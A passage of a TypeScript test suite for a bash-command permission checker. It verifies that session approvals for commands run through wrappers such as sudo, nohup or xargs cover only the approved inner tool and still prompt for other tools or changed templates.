  const policy: Record<string, PermissionState> = { "*": "allow" };

  describe.each([
    "nohup",
    "sudo",
    "env FOO=bar",
    "xargs",
    "doas",
    "sudo -u root nohup",
  ])("approved for %s mytool first", (wrapper) => {
    function grantFromApproval(): Ruleset {
      const asking = decide(policy, `${wrapper} mytool first`);
      expect(asking.state).toBe("ask");
      return [sessionRule("bash", suggestBashPattern(asking.command ?? ""))];
    }

    it("suggests the wrapper and its inner command", () => {
      expect(grantFromApproval()[0].pattern).toBe(`${wrapper} mytool *`);
    });

    it.each([`${wrapper} mytool second`, `${wrapper} mytool`])(
      "allows %s from the session",
      (command) => {
        const result = decide(policy, command, grantFromApproval());
        expect(result.state).toBe("allow");
        expect(result.source).toBe("session");
      },
    );

    it.each([`${wrapper} othertool second`, `${wrapper} mytool-other x`])(
      "still asks for %s",
      (command) => {
        const result = decide(policy, command, grantFromApproval());
        expect(result.state).toBe("ask");
        expect(result.source).not.toBe("session");
      },
    );
  });

  describe("approved for an xargs replacement template", () => {
    const command = "xargs -I X nohup X first";

    function grantFromApproval(): Ruleset {
      const asking = decide(policy, command);
      expect(asking.state).toBe("ask");
      return [sessionRule("bash", suggestBashPattern(asking.command ?? ""))];
    }

    it("suggests the whole command", () => {
      expect(grantFromApproval()[0].pattern).toBe(command);
    });

    it("allows the same command from the session", () => {
      expect(decide(policy, command, grantFromApproval()).source).toBe(
        "session",
      );
    });

    it("still asks when the template changes", () => {
      const result = decide(
        policy,
        "xargs -I X nohup X second",
        grantFromApproval(),
      );
      expect(result.state).toBe("ask");
      expect(result.source).not.toBe("session");
    });
  });
});
